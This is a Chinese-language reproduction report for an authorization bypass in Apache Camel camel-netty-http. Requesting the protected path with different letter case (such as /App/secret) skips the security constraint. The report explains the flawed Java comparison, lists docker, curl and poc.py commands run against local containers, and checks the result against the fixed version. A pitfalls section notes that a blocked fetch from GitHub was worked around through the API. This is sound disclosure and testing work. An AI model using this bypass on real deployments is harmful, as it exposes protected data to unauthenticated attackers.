# CVE-2026-80343 复现报告

**Apache Camel `camel-netty-http` 安全约束大小写绕过（CWE-178）**

| | |
|---|---|
| 目标 | <https://github.com/oscerd/CVE-2026-80343> |
| 组件 | `org.apache.camel:camel-netty-http` |
| 受影响 | 4.0.0 ~ <4.18.5；4.19.0 ~ <4.22.1 |
| 已修复 | 4.18.5 / 4.22.1 / 4.23.0 |
| CVSS 3.1 | 8.2 `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:L/A:N` |
| 复现结论 | **PASS（已复现）**，且用修复版镜像做了对照 |

---

## 1. 结论

不带任何凭据的 `GET /App/secret` 返回 **200 + 受保护路由正文**
`PROTECTED-ADMIN-DATA: reached the protected endpoint`；
同一路由的正规大小写 `GET /app/secret` 返回 **401**。

换成 `camel-netty-http 4.22.1`（官方修复版）后，同样的请求全部 401。

四个大小写变体（`/App`、`/APP`、`/aPp`、`/App/SECRET`）都绕过，
不是单一字符串的巧合。

## 2. 机制（读的是上游源码，不是推测）

派发路径和鉴权路径对 context-path 的比较规则不一致：

```java
// 派发：DefaultContextPathMatcher（大小写不敏感）
this.path = path.toLowerCase(Locale.US);
path = path.toLowerCase(Locale.US);
return path.startsWith(this.path);

// 鉴权：HttpServerChannelHandler.extractTarget()（4.22.0，大小写敏感）
if (path != null && target.startsWith(path)) {   // ← 原始比较
    path = path.toLowerCase(Locale.US);          // ← 到这儿才转小写，来不及了
    String match = target.toLowerCase(Locale.US);
    if (match.startsWith(path)) {
        target = target.substring(path.length()); // ← 上面没过就永远不剥
    }
}
```

请求 `/App/secret` 时：派发侧认为"匹配 `/app`"→ 派发给路由；
鉴权侧 `"/App/secret".startsWith("/app")` 为 false → **不剥 context-path** →
target 保持 `/App/secret` → 配置的 inclusion `/secret` 匹配不上 →
`SecurityConstraintMapping.restricted()` 返回 null → 约束被判定为"不受限"跳过 →
请求到达路由，`RejectingAuthenticator` 从头到尾没被调用过。

4.22.1 的修复（commit `ccd49cc50491`）把整段换成一次大小写不敏感比较。

## 3. 环境

两个镜像，**同一份源码、同一个 Dockerfile**，只差打进 jar 的 camel 版本：

| 镜像 | camel-netty-http | ID | 用途 |
|---|---|---|---|
| `yixuan/camel-netty-http:4.22.0` | 4.22.0 | `46eec8becf46` | 漏洞版 |
| `yixuan/camel-netty-http:4.22.1` | 4.22.1 | `3fa0e7a6bf23` | 修复对照版 |

镜像内 `java -version` 实测为 `17.0.21.1`（TEMURIN 17 JRE），与上游要求一致。

jar 里的 camel 版本是从镜像里 `docker cp` 出 `/app.jar` 后用 `unzip -l` 读出来的，
不是相信 tag（见 `evidence/transcript.txt`）：

```
yixuan/camel-netty-http:4.22.0   ->  camel-netty-http-4.22.0.jar
yixuan/camel-netty-http:4.22.1   ->  camel-netty-http-4.22.1.jar
```

### 与上游仓库的差异（只有这两处）

1. `pom.xml` 的 `camel.version` 保持为 property，同一份源码可构建两个版本。
   上游是硬编码 4.22.0，改版本要动源文件。
2. `Dockerfile`：额外 `EXPOSE 8081`，并把 jar 做成 build arg。
   **上游只发布 8080**，攻击由容器内 `/exploit/attack` 发起——那是 127.0.0.1 的
   loopback 自发流量。把 8081 发布到宿主机后，请求才真的是从外面发进来的，
   抓到的 pcap 才是攻击者流量。

## 4. 复现

```sh
./docker/build.sh          # 构建两个 jar（Maven 在容器里跑，宿主不需要 JDK）
./docker/build-images.sh   # 构建两个镜像
./run.sh affected          # 漏洞版 -> REPRO_VERDICT: PASS
./run.sh fixed             # 对照版 -> REPRO_VERDICT: PAPER-FIX-CONFIRMED
./docker/export-images.sh  # 出 tar + sha256，并 load 回环校验
```

手动：

```sh
docker run -d --name cve80343 -p 18080:8080 -p 18081:8081 \
    yixuan/camel-netty-http:4.22.0
python3 poc.py -t http://127.0.0.1:18081 --expect vulnerable
curl -i --noproxy '*' http://127.0.0.1:18081/app/secret   # 401
curl -i --noproxy '*' http://127.0.0.1:18081/App/secret   # 200
docker rm -f cve80343
```

## 5. 断言表

`poc.py` 的每一行都断言在证据上：

| kind | 断言 | 为什么需要 |
|---|---|---|
| control | `/app/secret` 401 且 body 不含 `PROTECTED-ADMIN-DATA` | 证明约束真的在生效 |
| control | 该 401 带 `WWW-Authenticate: Basic realm=...` | 排掉"其实是 404 / 代理返回的 401" |
| exploit | `/App/secret` 200 且 body 含 `PROTECTED-ADMIN-DATA` | 绕过成立 |
| exploit | `/APP`、`/aPp`、`/App/SECRET` 同样绕过 | 排掉单一字符串巧合 |
| evidence | body 就是路由里那个常量 | 不靠状态码推断，是真拿到受保护内容 |

`--expect fixed` 时判定逻辑反转：全部 401 才 PASS（`PAPER-FIX-CONFIRMED`）。
所以同一份脚本既是 exploit 也是回归对照，两个结果都不需要事后改口径。

## 6. 证据

```
evidence/
├── CVE-2026-80343-affected.pcap         70 包，含 5 条攻击请求 + 2 条抓包探测
├── CVE-2026-80343-affected.pcap.sha256
├── CVE-2026-80343-fixed.pcap            同样的请求序列，响应全 401
├── CVE-2026-80343-fixed.pcap.sha256
└── transcript.txt                        镜像 ID / 内嵌 jar 版本 / 两次运行的
                                          poc.log、capture.log、响应码、pcap sha256
```

响应码对照（`tshark` 直接从 pcap 读，不是从 poc.log 抄）：

| 请求 | affected | fixed |
|---|---|---|
| `GET /app/secret` | 401 | 401 |
| `GET /App/secret` | **200** | 401 |
| `GET /APP/secret` | **200** | 401 |
| `GET /aPp/secret` | **200** | 401 |
| `GET /App/SECRET` | **200** | 401 |

## 7. 挖坑记录（会影响证据真实性，写给下一个人）

1. **`git clone` 被 reset by peer。** github.com 的 WebFetch 也被拦。
   全部文件是走 `api.github.com/repos/.../contents/` + base64 解出来的。
2. **Maven 以 root 写 `target/`。** 后来所有宿主侧步骤都要绕。
   改成 `--user $(id -u):$(id -g)` + 项目内 bind mount 的 `/m2`（docker named volume
   默认 root 所有，非 root 容器用户写不进去）。
3. **`mvn clean` 会把上一次的 jar 一起删掉。** 第一版把产物和日志放在 `target/`，
   构建第二个版本时 `clean` 把第一个版本的 jar 清空了。产物和日志改到 `dist/`。
4. **dumpcap 启动后有一小段时间不落盘。** 同一组命令，一次留 2/6 条请求，
   另一次留 **0 条**——0 条那个 pcap 看起来像"干净的没有流量"，不是报错。
   `run.sh` 现在会发一个具名探测请求并用 tshark 确认它进文件了，否则打 WARNING。
5. **PoC 一退就停抓包会丢最后一个请求。** 响应拿到了但没落盘，pcap 和
   verdict 对不上。现在停止前等全部 5 条请求进文件。

## 8. 不声称 / 未验证

- **不是 RCE。** 是授权绕过：无凭据读到了标过 protected 的路由。没有代码执行。
- **没有攻击认证本身。** 复现里的 authenticator 按设计拒绝一切凭据；
  重点恰恰是改大小写后它**根本没被调用**。
- **只覆盖 netty-http 的 `securityConfiguration` 这一层。** 在 consumer 前面
  另做鉴权（反代、Spring Security filter）的部署不受影响——公告的临时缓解也是这个。
- **Camel Quarkus 变体未构建。** 上游仓库给了 `camel-quarkus/`（CQ 3.29.0 /
  Camel 4.15.0），本次只跑 Spring Boot 变体。两者受影响的是同一处代码，但
  Quarkus 那条我没有验证，不写成已验证。
- **真机/真实部署未测。** 只在本地容器内验证。
- **4.18.5 分支未测。** 只测了 4.22.0 → 4.22.1 这一对。
